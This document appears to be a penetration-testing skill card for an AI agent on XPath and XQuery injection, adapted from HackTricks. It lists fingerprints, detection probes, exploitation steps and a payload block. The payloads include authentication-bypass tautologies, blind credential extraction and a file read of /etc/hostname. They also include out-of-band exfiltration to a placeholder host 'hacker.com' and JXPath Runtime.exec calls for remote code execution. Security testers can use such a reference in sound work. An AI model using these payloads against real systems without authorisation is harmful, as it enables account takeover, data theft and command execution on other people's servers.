---
name: xpath-injection
description: XPath and XQuery injection. Breaking out of an XPath expression with OR-tautologies and boolean/blind extraction to bypass authentication and read arbitrary nodes from XML datastores, plus JXPath/engine-specific Java-method invocation that reaches RCE. Triggers: XML-backed login or lookup, inputs reaching //user[name='...'] expressions. Use when user input is concatenated into an XPath or XQuery query.
---

# xpath-injection — consolidated hunting skill

> **Consolidated skill (card-built).** Folded from the methodology/cards/vuln library; card sources are cited inline. The cards directory under the engagement tree is left intact.

# ═══ Technique cards (folded from methodology/cards/vuln) ═══

_1 technique card folded into this skill:_

- `xpath-injection.md`

## Cross-references (full text lives in the sibling skill)

- `sql-login-bypass.md` — primary home: `sqli` skill

## Cards

<!-- card:xpath-injection.md -->
### ▸ XPath Injection
*source: `methodology/cards/vuln/xpath-injection.md`*

# XPath Injection

`pentesting-web/xpath-injection.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xpath-injection.md)

> User input concatenated into XPath/XQuery queries over XML lets an attacker bypass authentication, dump the entire XML datastore node-by-node, read files, and in Apache Commons JXPath contexts call Java methods for RCE.

## Fire when you see (fingerprints)
- Login/search forms backed by XML user stores (data.xml, users.xml) rather than SQL
- Query shapes like string(//user[name/text()='X' and password/text()='Y']/account/text())
- PHP code building XPath from $_POST (e.g. /usuarios/usuario[cuenta="..." and passwd="..."])
- App errors referencing XPath, XMLDOM, SelectionLanguage, or XQuery/XPath 2.0 evaluators
- GeoTools/GeoServer stacks (JXPath property-name evaluation) or any Apache Commons JXPath usage
- True/false differential responses when injecting ' or '1'='1 into auth fields


## Detection
- Inject OR tautologies into username/password: ' or '1'='1 , " or "1"="1 , ' or ''=' and watch for auth bypass
- Submit ' or 1]%00 (null injection) and observe parse truncation behavior
- Insert a single quote/bracket and look for XPath syntax errors or node-count changes
- Boolean blind: ' or string-length(//user[position()=1]/child::node()[position()=1])=4 or ''=' and diff responses
- Timing/error oracle with ... and ( if ($employee/role=2) then error() else 0 ) — error() aborts query
- For JXPath: probe java.lang.System.getProperty('java.version') for a harmless property result or java.lang.Thread.sleep(5000) for a timing signal


## Exploitation
- Authentication bypass via OR tautology in one or both fields (AND is evaluated first — use ' or true() or ')
- Account selection by name: admin' or '1'='2 to pin the returned account
- String extraction / data dump by injecting union-like node unions: ') or 1=1] | //user/password[('')=(' to pull all names+passwords, ')] | //user/*[3] | a[(' for every password
- Schema/structure recovery blind via count(/*), count(/*[1]/*), name(/*[1]), string-to-codepoints(substring(name(...),1,1))
- Blind char-by-char extraction with substring()+comparison or codepoints-to-string, bisecting code points
- File read: doc('file://protected/secret.xml') (XML only); XPath 2.0+ unparsed-text('file:///etc/hostname') and unparsed-text-available() for non-XML text
- Apache Commons JXPath extension functions: call Java constructors/static/instance methods — exec(java.lang.Runtime.getRuntime(),'id') for command execution (GeoServer/GeoTools CVE-2024-36401 class)


## Escalation
- Auth bypass -> admin account selection -> full credential table extraction
- Blind boolean -> full XML document dump including passwords
- JXPath method-call injection -> RCE via Runtime.exec
- OOB schema/data exfil with doc(concat('http://hacker.com/oob/', RESULTS)) / doc-available() when in-band output is blind


## Bypasses
- Null-byte injection ' or 1]%00 to truncate trailing predicate
- AND-first operator precedence handled by wrapping payload in ' or ... or '
- Quote-balancing via | union syntax ')] | //node()[('')=(' when output only echoes matched strings
- not(doc-available(...)) to invert OOB boolean when needed


## Payloads
```
' or '1'='1
admin' or '1'='2
' or 1]%00
') or 1=1] | //user/password[('')=('
'or position()=2 or'
' or substring((//user[position()=1]/child::node()[position()=1]),1,1)="a" or ''='
doc(concat("http://hacker.com/oob/", /Employees/Employee[1]/username))
unparsed-text('file:///etc/hostname')
exec(java.lang.Runtime.getRuntime(), 'id')
```


## Tools
- xcat
- xxxpwn
- xxxpwn_smart
- xpath-blind-explorer
- XmlChor


## Notes
- doc() needs parseable XML; unparsed-text() reads raw text but can be host-restricted and breaks on chars invalid in XML
- JXPath method calls are NOT a feature of ordinary XPath evaluators — only test when input reaches a JXPath expression
- IE 5-9 index first node as [0]; set SelectionLanguage=XPath


## Related
- xml-injection.md (if input lands in an XML document not an XPath query)
- xslt-server-side-injection (attacker controls stylesheet)
- GeoServer CVE-2024-36401 JXPath RCE

---

